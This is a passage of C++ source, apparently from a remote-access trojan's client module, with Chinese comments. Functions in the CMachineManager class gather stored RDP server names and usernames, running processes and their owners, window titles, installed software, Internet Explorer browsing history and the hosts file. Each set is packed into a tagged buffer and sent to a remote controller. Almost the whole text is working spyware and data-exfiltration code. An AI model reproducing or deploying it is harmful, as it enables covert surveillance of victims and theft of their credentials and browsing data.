	TCHAR			path[MAX_PATH] = { 0 };		//拼接路径
	CHAR			username[MAX_PATH];
	DWORD			len = MAX_PATH;
	DWORD			charLength = 256;  //想要读取多少字节并返回实际读取到的字符长度
	DWORD			dwType = REG_SZ;
	char*			subKey = (char*)"SOFTWARE\\Microsoft\\Terminal Server Client\\Servers";

	lpList = (BYTE*)LocalAlloc(LPTR, nBufferSize);
	//赋值数据头
	lpList[0] = TOKEN_MACHINE_MSTSC;
	dwOffset = 1;

	__try {

		if (RegOpenKeyEx(HKEY_CURRENT_USER, subKey, 0, KEY_READ, &hKey) == ERROR_SUCCESS)
		{
			while (RegEnumKeyEx(hKey, dwIndexs, keyName, &charLength, NULL, NULL, NULL, NULL) == ERROR_SUCCESS)
			{
				++dwIndexs;
				wsprintf(path, "%s\\%s\\", subKey, keyName);

				if (RegOpenKeyExA(HKEY_CURRENT_USER, path, NULL, KEY_READ, &hKey2) == ERROR_SUCCESS)
				{
					if (RegQueryValueExA(hKey2, "UsernameHint", NULL, &dwType, (LPBYTE)username, &len) == ERROR_SUCCESS)
					{
						len = MAX_PATH;
						strlens = strlen(keyName)+1;
						memcpy(lpList + dwOffset, keyName, strlens);
						dwOffset += strlens;

						strlens = strlen(username)+1;
						memcpy(lpList + dwOffset, username, strlens);
						dwOffset += strlens;
					}

					RegCloseKey(hKey2);
				}
				charLength = 256;
			}
			RegCloseKey(hKey);
		}

	}
	__except (1)
	{
		LocalFree(lpList);
		lpList = NULL;
	}

	if (lpList)
	{
		lpList = (LPBYTE)LocalReAlloc(lpList, dwOffset, LMEM_ZEROINIT | LMEM_MOVEABLE);
	}
	
	return lpList;

}
//发送远程连接记录
void CMachineManager::SendMstscList()
{

	LPBYTE	lpBuffer = GetRemoteList();
	if (lpBuffer == NULL)
		return;
	Send((LPBYTE)lpBuffer, LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}
//dos转nt路径
BOOL DosPathToNtPath(LPTSTR pszDosPath, LPTSTR pszNtPath)
{
	TCHAR			szDriveStr[500];
	TCHAR			szDrive[3];
	TCHAR			szDevName[100];
	INT				cchDevName;
	INT				i;

	//检查参数
	if (!pszDosPath || !pszNtPath)
		return FALSE;

	//获取本地磁盘字符串
	if (GetLogicalDriveStrings(sizeof(szDriveStr), szDriveStr))
	{
		for (i = 0; szDriveStr[i]; i += 4)
		{
			if (!lstrcmpi(&(szDriveStr[i]), _T("A:\\")) || !lstrcmpi(&(szDriveStr[i]), _T("B:\\")))
				continue;

			szDrive[0] = szDriveStr[i];
			szDrive[1] = szDriveStr[i + 1];
			szDrive[2] = _T('\0');
			if (!QueryDosDevice(szDrive, szDevName, 100))//查询 Dos 设备名
				return FALSE;

			cchDevName = lstrlen(szDevName);
			if (_tcsnccmp(pszDosPath, szDevName, cchDevName) == 0)//命中
			{
				lstrcpy(pszNtPath, szDrive);//复制驱动器
				lstrcat(pszNtPath, pszDosPath + cchDevName);//复制路径
				return TRUE;
			}
		}
	}

	lstrcpy(pszNtPath, pszDosPath);

	return FALSE;
}

//获取进程用户
BOOL GetProcessUserName(HANDLE hProcess, TCHAR* strProcessUser)
{
	HANDLE hToken = NULL;
	BOOL bFuncReturn = FALSE;
	PTOKEN_USER pToken_User = NULL;
	DWORD dwTokenUser = 0;
	TCHAR szAccName[MAX_PATH] = { 0 };
	TCHAR szDomainName[MAX_PATH] = { 0 };
	HANDLE hProcessToken = NULL;
	if (hProcess != NULL)
	{
		// 提升本进程的权限
		bFuncReturn = ::OpenProcessToken(hProcess, TOKEN_QUERY, &hToken);
		if (bFuncReturn == 0) // 失败
			return FALSE;

		if (hToken != NULL)
		{
			::GetTokenInformation(hToken, TokenUser, NULL, 0L, &dwTokenUser);
			if (dwTokenUser > 0)
			{
				pToken_User = (PTOKEN_USER)::GlobalAlloc(GPTR, dwTokenUser);
			}

			if (pToken_User != NULL)
			{
				bFuncReturn = ::GetTokenInformation(hToken, TokenUser, pToken_User, dwTokenUser, &dwTokenUser);
			}

			if (bFuncReturn != FALSE && pToken_User != NULL)
			{
				SID_NAME_USE eUse = SidTypeUnknown;
				DWORD dwAccName = 0L;
				DWORD dwDomainName = 0L;
				PSID  pSid = pToken_User->User.Sid;
				bFuncReturn = ::LookupAccountSid(NULL, pSid, NULL, &dwAccName,
					NULL, &dwDomainName, &eUse);

				if (dwAccName > 0 && dwAccName < MAX_PATH && dwDomainName>0 && dwDomainName <= MAX_PATH)
				{
					bFuncReturn = ::LookupAccountSid(NULL, pSid, szAccName, &dwAccName,
						szDomainName, &dwDomainName, &eUse);
				}

				if (bFuncReturn != 0)
					lstrcpy(strProcessUser, szAccName);

			}
		}
	}

	if (pToken_User != NULL)
		::GlobalFree(pToken_User);

	if (hToken != NULL)
		::CloseHandle(hToken);

	return TRUE;
}

//发送进程列表
void CMachineManager::SendProcessList()
{
	LPBYTE	lpBuffer = getProcessList();
	if (lpBuffer == NULL)
		return;

	Send((LPBYTE)lpBuffer, LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}

TCHAR szBuf_title[MAX_PATH] = {0};

static BOOL CALLBACK lpEnumFunc(HWND hwnd, LPARAM lParam)
{
	DWORD* dwProcessId = (DWORD*)lParam;
	DWORD  processId;
	GetWindowThreadProcessId(
		hwnd,			// 窗口句柄
		&processId		// 接收 PID 的指针
	);

	if (processId == *dwProcessId && hwnd != NULL) {
		GetWindowText(hwnd, szBuf_title, MAX_PATH);
	}
	return TRUE;
}

// 根据 PID 获取 HWND
void GetHWndsByProcessID(DWORD processID)
{
	memset(szBuf_title, 0, MAX_PATH * sizeof(TCHAR));
	EnumWindows(lpEnumFunc, (LPARAM)&processID);
}

//判断进程位数
bool CMachineManager::Is64BitPorcess(DWORD dwProcessID)
{
	HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, dwProcessID);
	if (hProcess)
	{
		typedef BOOL(WINAPI* LPFN_ISWOW64PROCESS) (HANDLE, PBOOL);
		LPFN_ISWOW64PROCESS fnIsWow64Process = (LPFN_ISWOW64PROCESS)GetProcAddress(GetModuleHandleW(L"kernel32"), "IsWow64Process");
		if (NULL != fnIsWow64Process)
		{
			BOOL bIsWow64 = false;
			fnIsWow64Process(hProcess, &bIsWow64);
			CloseHandle(hProcess);
			if (bIsWow64)
			{
				return false;
			}
			else
			{
				return true;
			}
		}
	}

	return TRUE;
}

//获取进程列表
LPBYTE CMachineManager::getProcessList()
{
	HANDLE			hSnapshot = NULL;
	HANDLE			hProcess = NULL;
	PROCESSENTRY32	pe32 = { 0 };
	TCHAR			strProcessName[MAX_PATH] = { 0 };
	TCHAR            strProcessUser[MAX_PATH] = { 0 };
	LPBYTE			lpBuffer = NULL;
	DWORD			dwOffset = 0;
	DWORD			dwLength = 0;
	DWORD           dwWorkingSetSize = 0;
	DWORD           dwFileSize = 0;
	PROCESS_MEMORY_COUNTERS pmc;

	//打开进程快照
	hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (hSnapshot == INVALID_HANDLE_VALUE)
		return NULL;

	pe32.dwSize = sizeof(PROCESSENTRY32);
	//初始化1024内存
	lpBuffer = (LPBYTE)LocalAlloc(LPTR, 1024);
	//设置TOKEN
	lpBuffer[0] = TOKEN_MACHINE_PROCESS;
	//移动偏移
	dwOffset = 1;

	if (Process32First(hSnapshot, &pe32))
	{
		do
		{
			hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pe32.th32ProcessID);
			if ((pe32.th32ProcessID != 0))
			{
				if (GetModuleFileNameExA(hProcess, 0, strProcessName, MAX_PATH) == 0)
				{
					lstrcpy(strProcessName, _T("-"));
				}

		

				memset(strProcessUser, 0, sizeof(strProcessUser));

				//获取当前进程的用户
				if (GetProcessUserName(hProcess, strProcessUser))
				{
					if (lstrlen(strProcessUser) == 0)
						lstrcpy(strProcessUser, _T("-"));
				}
				else
					lstrcpy(strProcessUser, _T("-"));



				// 此进程占用数据大小
				dwLength = sizeof(DWORD) * 5 + sizeof(bool) + MAX_PATH * sizeof(TCHAR) + lstrlen(pe32.szExeFile) * sizeof(TCHAR) + lstrlen(strProcessName) * sizeof(TCHAR) + lstrlen(strProcessUser) * sizeof(TCHAR) + 6;
				// 缓冲区太小，再重新分配下
				if (LocalSize(lpBuffer) < (dwOffset + dwLength))
					lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, (dwOffset + dwLength), LMEM_ZEROINIT | LMEM_MOVEABLE);

			

				memcpy(lpBuffer + dwOffset, &(pe32.th32ProcessID), sizeof(DWORD));
				dwOffset += sizeof(DWORD);

				bool is64 = Is64BitPorcess(pe32.th32ProcessID);
				memcpy(lpBuffer + dwOffset, &is64, sizeof(bool));
				dwOffset += sizeof(bool);




				GetHWndsByProcessID(pe32.th32ProcessID);
				memcpy(lpBuffer + dwOffset, szBuf_title, MAX_PATH * sizeof(TCHAR));
				dwOffset += MAX_PATH * sizeof(TCHAR);



				memcpy(lpBuffer + dwOffset, pe32.szExeFile, lstrlen(pe32.szExeFile) * sizeof(TCHAR) + 2);
				dwOffset += lstrlen(pe32.szExeFile) * sizeof(TCHAR) + 2;

				memcpy(lpBuffer + dwOffset, strProcessName, lstrlen(strProcessName) * sizeof(TCHAR) + 2);
				dwOffset += lstrlen(strProcessName) * sizeof(TCHAR) + 2;

				DWORD dwPriClass = GetPriorityClass(hProcess);
				memcpy(lpBuffer + dwOffset, &dwPriClass, sizeof(DWORD));
				dwOffset += sizeof(DWORD);



				dwPriClass = pe32.cntThreads;
				memcpy(lpBuffer + dwOffset, &dwPriClass, sizeof(DWORD));
				dwOffset += sizeof(DWORD);

				memcpy(lpBuffer + dwOffset, strProcessUser, lstrlen(strProcessUser) * sizeof(TCHAR) + 2);
				dwOffset += lstrlen(strProcessUser) * sizeof(TCHAR) + 2;

				ZeroMemory(&pmc, sizeof(pmc));
				pmc.cb = sizeof(PROCESS_MEMORY_COUNTERS);
				if (GetProcessMemoryInfo(hProcess, &pmc, sizeof(pmc)))
				{
					dwWorkingSetSize = (DWORD)(pmc.WorkingSetSize / 1024);		//单位为k
				}
				else
					dwWorkingSetSize = 0;


				memcpy(lpBuffer + dwOffset, &dwWorkingSetSize, sizeof(DWORD));
				dwOffset += sizeof(DWORD);

				HANDLE handle = CreateFile(strProcessName, GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
				if (handle != INVALID_HANDLE_VALUE)
				{
					dwFileSize = GetFileSize(handle, NULL) / 1024;
					CloseHandle(handle);
				}
				else
					dwFileSize = 0;


				memcpy(lpBuffer + dwOffset, &dwFileSize, sizeof(DWORD));
				dwOffset += sizeof(DWORD);
			}

			CloseHandle(hProcess);//新修改

		} while (Process32Next(hSnapshot, &pe32));
	}

	lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, dwOffset, LMEM_ZEROINIT | LMEM_MOVEABLE);
	CloseHandle(hSnapshot);
	return lpBuffer;
}

//根据进程ID获取窗口句柄
HWND CMachineManager::GetHwndByPid(DWORD dwProcessID)
{
	//返回Z序顶部的窗口句柄
	HWND hWnd = ::GetTopWindow(0);

	while (hWnd)
	{
		DWORD pid = 0;
		//根据窗口句柄获取进程ID
		DWORD dwTheardId = ::GetWindowThreadProcessId(hWnd, &pid);

		if (dwTheardId != 0)
		{
			if (pid == dwProcessID)
			{
				return hWnd;
			}
		}
		//返回z序中的前一个或后一个窗口的句柄
		hWnd = ::GetNextWindow(hWnd, GW_HWNDNEXT);

	}
	return 0;
}
//获取窗口列表
LPBYTE CMachineManager::getWindowsList()
{

	LPBYTE	lpBuffer = NULL;
	EnumWindows((WNDENUMPROC)EnumWindowsProc, (LPARAM)&lpBuffer);

	lpBuffer[0] = TOKEN_MACHINE_WINDOWS;
	return lpBuffer;

}
//发送窗口列表信息
void CMachineManager::SendWindowsList()
{
	LPBYTE	lpBuffer = getWindowsList();
	if (lpBuffer == NULL)
		return;
	Send((LPBYTE)lpBuffer,LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}

//遍历顶级窗口
bool CALLBACK CMachineManager::EnumWindowsProc(HWND hwnd, LPARAM lParam)
{

	DWORD dwOffset = 0;
	LPBYTE lpBuffer = *(LPBYTE*)lParam;
	WINDOWSINFO m_ibfo = {0};

	//判断是否可见
	if (IsWindowVisible(hwnd))
		m_ibfo.canlook = true;
	else
		m_ibfo.canlook = false;



	memset(m_ibfo.strTitle, 0, sizeof(m_ibfo.strTitle));

	try
	{

		if (lpBuffer == NULL)
		{
			lpBuffer = (LPBYTE)LocalAlloc(LPTR, 1);
			dwOffset = 1;
		}
		else
			dwOffset = LocalSize(lpBuffer);



		lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, dwOffset + sizeof(WINDOWSINFO), LMEM_ZEROINIT | LMEM_MOVEABLE);


	}
	catch (...)
	{

		return true;
	}

	DWORD ProcessID = 0;


	GetWindowThreadProcessId(hwnd, &ProcessID);

	GetWindowText(hwnd, m_ibfo.strTitle, 1024);


	RECT m_rect;
	GetWindowRect(hwnd, &m_rect);


	m_ibfo.w = m_rect.right - m_rect.left;	m_ibfo.h = m_rect.bottom - m_rect.top;

	m_ibfo.m_poceessid = ProcessID;
	m_ibfo.m_hwnd = (DWORD)hwnd;

	memcpy(lpBuffer + dwOffset, &m_ibfo, sizeof(WINDOWSINFO));

	*(LPBYTE*)lParam = lpBuffer;



	return true;
}

//发送安装信息
void CMachineManager::SendSoftWareList()
{
	LPBYTE	lpBuffer = getSoftWareList();
	if (lpBuffer == NULL)
		return;

	Send((LPBYTE)lpBuffer,LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}

//获取安装信息
LPBYTE CMachineManager::getSoftWareList()
{
	const int  MAX_LEG = 256 * sizeof(TCHAR);

	LPBYTE 	lpBuffer = NULL;
	DWORD	dwOffset = 1;
	DWORD   dwLength = 0;
	TCHAR regBufferValue[MAX_LEG] = { 0 };
	TCHAR regDisplayName[MAX_LEG] = { 0 };
	TCHAR regPublisher[MAX_LEG] = { 0 };
	TCHAR regDisplayVersion[MAX_LEG] = { 0 };
	TCHAR regInstallDate[MAX_LEG] = { 0 };
	TCHAR regUninstallString[MAX_LEG] = { 0 };

	lpBuffer = (LPBYTE)LocalAlloc(LPTR, 1024);
	if (lpBuffer == NULL)
		return NULL;

	lpBuffer[0] = TOKEN_MACHINE_SOFTWARE;

	int n = 0;
	HKEY hKey;
	DWORD dwRegNum = MAX_LEG;
	TCHAR regBufferName[MAX_LEG] = { 0 };
	if (RegOpenKeyEx(HKEY_LOCAL_MACHINE, _T("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall"),
		NULL, KEY_READ, &hKey) == ERROR_SUCCESS)
	{
		if (RegQueryInfoKey(hKey, NULL, NULL, NULL, &dwRegNum, NULL, NULL, NULL, NULL, NULL, NULL, NULL) == ERROR_SUCCESS)
		{

			for (int i = 0; i < (int)dwRegNum; i++)
			{
				DWORD dwRegSize = MAX_LEG;
				RegEnumKeyEx(hKey, i, regBufferName, &dwRegSize, NULL, NULL, NULL, NULL);
				DWORD dwType;
				HKEY hSubKey;
				if (RegOpenKeyEx(hKey, regBufferName, NULL, KEY_READ, &hSubKey) == ERROR_SUCCESS)
				{

					dwRegSize = MAX_LEG;
					memset(regDisplayName, 0, MAX_LEG);
					RegQueryValueEx(hSubKey, _T("DisplayName"), 0, &dwType, (LPBYTE)regDisplayName, &dwRegSize);


					dwRegSize = MAX_LEG;
					memset(regBufferValue, 0, MAX_LEG);

					RegQueryValueEx(hSubKey, _T("ParentKeyName"), 0, &dwType, (LPBYTE)regBufferValue, &dwRegSize);
					if (lstrlen(regDisplayName) == 0 || lstrcmp(regBufferValue, _T("OperatingSystem")) == 0) //判断是否是补丁信息 
					{
						continue;
					}


					dwRegSize = MAX_LEG;
					memset(regPublisher, 0, MAX_LEG);
					RegQueryValueEx(hSubKey, _T("Publisher"), 0, &dwType, (LPBYTE)regPublisher, &dwRegSize);


					dwRegSize = MAX_LEG;
					memset(regDisplayVersion, 0, MAX_LEG);
					RegQueryValueEx(hSubKey, _T("DisplayVersion"), 0, &dwType, (LPBYTE)regDisplayVersion, &dwRegSize);


					dwRegSize = MAX_LEG;
					memset(regInstallDate, 0, MAX_LEG);
					// 判断是否能在注册表中获取到安装时间, 否取子项创建时间
					if (RegQueryValueEx(hSubKey, _T("InstallDate"), 0, &dwType, (LPBYTE)regInstallDate, &dwRegSize) == ERROR_SUCCESS)
					{
					}
					else
					{
						FILETIME fileLastTime;
						RegQueryInfoKey(hSubKey, NULL, NULL, NULL, NULL, NULL, NULL, NULL,
							NULL, NULL, NULL, &fileLastTime);
						SYSTEMTIME sTime, stLocal;
						FileTimeToSystemTime(&fileLastTime, &sTime);
						SystemTimeToTzSpecificLocalTime(NULL, &sTime, &stLocal);
						TCHAR tchTime[MAX_LEG] = { 0 };
						wsprintf(tchTime, _T("%d/%02d/%02d"), stLocal.wYear, stLocal.wMonth, stLocal.wDay);
						lstrcpy(regInstallDate, tchTime);
					}

					dwRegSize = MAX_LEG;
					memset(regUninstallString, 0, MAX_LEG);
					RegQueryValueEx(hSubKey, _T("UninstallString"), 0, &dwType, (LPBYTE)regUninstallString, &dwRegSize);


					// 缓冲区太小，再重新分配下
					dwLength = lstrlen(regDisplayName) * sizeof(TCHAR) + lstrlen(regPublisher) * sizeof(TCHAR) + lstrlen(regDisplayVersion) * sizeof(TCHAR) + lstrlen(regInstallDate) * sizeof(TCHAR) + lstrlen(regUninstallString) * sizeof(TCHAR) + 11;
					if (LocalSize(lpBuffer) < (dwOffset + dwLength))
						lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, (dwOffset + dwLength), LMEM_ZEROINIT | LMEM_MOVEABLE);


					memcpy(lpBuffer + dwOffset, regDisplayName, lstrlen(regDisplayName) * sizeof(TCHAR) + 2);
					dwOffset += lstrlen(regDisplayName) * sizeof(TCHAR) + 2;

					memcpy(lpBuffer + dwOffset, regPublisher, lstrlen(regPublisher) * sizeof(TCHAR) + 2);
					dwOffset += lstrlen(regPublisher) * sizeof(TCHAR) + 2;

					memcpy(lpBuffer + dwOffset, regDisplayVersion, lstrlen(regDisplayVersion) * sizeof(TCHAR) + 2);
					dwOffset += lstrlen(regDisplayVersion) * sizeof(TCHAR) + 2;

					memcpy(lpBuffer + dwOffset, regInstallDate, lstrlen(regInstallDate) * sizeof(TCHAR) + 2);
					dwOffset += lstrlen(regInstallDate) * sizeof(TCHAR) + 2;

					memcpy(lpBuffer + dwOffset, regUninstallString, lstrlen(regUninstallString) * sizeof(TCHAR) + 2);
					dwOffset += lstrlen(regUninstallString) * sizeof(TCHAR) + 2;
				}
			}
		}
	}
	else
	{
		return FALSE; //打开键失败
	}

	RegCloseKey(hKey);

	lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, dwOffset, LMEM_ZEROINIT | LMEM_MOVEABLE);

	return lpBuffer;
}

//发送ie历史记录
void CMachineManager::SendIEHistoryList()
{
	LPBYTE	lpBuffer = getIEHistoryList();
	if (lpBuffer == NULL)
		return;

	Send((LPBYTE)lpBuffer, LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}

//获取ie历史记录
LPBYTE CMachineManager::getIEHistoryList()
{
	HRESULT   hr;
	IUrlHistoryStg2* puhs;
	IEnumSTATURL* pesu;
	STATURL   su;
	ULONG   celt = 0;
	CoInitialize(NULL);
	hr = CoCreateInstance(CLSID_CUrlHistory, NULL, CLSCTX_INPROC_SERVER, IID_IUrlHistoryStg, (LPVOID*)&puhs);
	LPBYTE	lpBuffer = NULL;
	DWORD	dwOffset = 1;
	DWORD	dwLength = 0;
	lpBuffer = (LPBYTE)LocalAlloc(LPTR, 100);
	lpBuffer[0] = TOKEN_MACHINE_HTML;
	Browsinghistory m_Browsinghistory;
	dwLength = sizeof(Browsinghistory);
	if (SUCCEEDED(hr))
	{
		hr = puhs->EnumUrls(&pesu);
		if (SUCCEEDED(hr))
		{
			while (SUCCEEDED(pesu->Next(1, &su, &celt)) && celt > 0)
			{
				RtlZeroMemory(&m_Browsinghistory, sizeof(Browsinghistory));
				if ((su.pwcsUrl != NULL) && (lstrlenW(su.pwcsUrl) < 1024))
					memcpy(m_Browsinghistory.strUrl, su.pwcsUrl, lstrlenW(su.pwcsUrl) * 2);
				else
					wsprintfW(m_Browsinghistory.strUrl, L"-");
				if ((su.pwcsTitle != NULL) && (lstrlenW(su.pwcsTitle) < 1024))
					memcpy(m_Browsinghistory.strTitle, su.pwcsTitle, lstrlenW(su.pwcsTitle) * 2);
				else
					wsprintfW(m_Browsinghistory.strTitle, L"-");
				SYSTEMTIME  st;
				if (&su.ftLastVisited != NULL)
				{
					FileTimeToSystemTime(&su.ftLastVisited, &st);
					wsprintfA(m_Browsinghistory.strTime, "%d-%d-%d %d:%d:%d", st.wYear, st.wMonth, st.wDay, st.wHour, st.wSecond, st.wMinute);
				}
				else
				{
					wsprintfA(m_Browsinghistory.strTime, _T("-"));
				}
				if (LocalSize(lpBuffer) < (dwOffset + dwLength))
					lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, (dwOffset + dwLength), LMEM_ZEROINIT | LMEM_MOVEABLE);

				memcpy(lpBuffer + dwOffset, &m_Browsinghistory, sizeof(Browsinghistory));
				dwOffset += sizeof(Browsinghistory);
			}
			pesu->Release();
			puhs->Release();
		}

	}
	CoUninitialize();
	lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, dwOffset, LMEM_ZEROINIT | LMEM_MOVEABLE);
	return lpBuffer;
}

//host信息
void CMachineManager::SendHostsList()
{
	TCHAR szHostsFile[MAX_PATH] = { 0 };
	BOOL bIsWow64 = FALSE;
	HANDLE hFile = INVALID_HANDLE_VALUE;
	DWORD dwSize = 0, dwRead;
	LPBYTE lpBuffer = NULL;


	GetWindowsDirectory(szHostsFile, sizeof(szHostsFile));
	::IsWow64Process(::GetCurrentProcess(), &bIsWow64);
	if (bIsWow64)
		lstrcat(szHostsFile, _T("\\sysnative\\drivers\\etc\\hosts"));
	else
		lstrcat(szHostsFile, _T("\\system32\\drivers\\etc\\hosts"));

	SetFileAttributes(szHostsFile, FILE_ATTRIBUTE_NORMAL);
	hFile = CreateFile(szHostsFile, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_ALWAYS, 0, NULL);
	if (hFile == INVALID_HANDLE_VALUE)
		return;
	dwSize = GetFileSize(hFile, NULL);
	lpBuffer = (LPBYTE)LocalAlloc(LPTR, dwSize + 2);
	if (!ReadFile(hFile, lpBuffer + 1, dwSize, &dwRead, NULL))
	{
		LocalFree(lpBuffer);
		CloseHandle(hFile);
		return;
	}
	CloseHandle(hFile);

	lpBuffer[0] = TOKEN_MACHINE_HOSTS;
	Send((LPBYTE)lpBuffer, (UINT)LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}